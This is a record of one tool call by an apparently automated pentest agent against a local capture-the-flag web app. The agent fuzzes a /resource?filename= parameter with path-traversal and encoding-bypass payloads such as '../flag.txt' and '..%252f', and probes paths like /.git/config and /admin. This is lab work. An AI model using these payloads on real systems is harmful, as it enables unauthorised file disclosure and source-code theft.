# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"expectations":"出现非 404 且内容不同于 CSS 的响应, 说明遍历或白名单绕过成立","identifier":"resource_variant_matrix","params":{"concurrent":6,"fuzztag":true,"max-body-size":600,"max-requests":12,"query":{"filename":"{{params(p)}}"},"timeout":10,"url":"http://127.0.0.1:32926/resource","variables":{"p":["flag.txt","flag","../flag.txt","../../flag.txt","....//....//flag.txt","..%252f..%252fflag.txt","%2e%2e%2fflag.txt","static/flag.txt","css/../flag.txt","robots.txt","app.py","../app.py"]}},"reason":"用多种编码/变体测试 /resource?filename= 是否能读到 flag 或其他文件","tool_name":"do_http_request"},{"expectations":"发现可直接访问的 flag 资源或其他敏感静态文件","identifier":"static_path_enum","params":{"concurrent":6,"fuzztag":true,"max-body-size":600,"max-requests":12,"timeout":10,"url":"http://127.0.0.1:32926{{params(path)}}","variables":{"path":["/robots.txt","/flag","/flag.txt","/static/flag.txt","/static/flag","/.git/config","/.git/HEAD","/sitemap.xml","/admin","/resource?filename=flag.txt"]}},"reason":"直接路径枚举常见 flag/静态资源/.git 入口","tool_name":"do_http_request"}],"identifier":"resource_and_static_enum"}
```

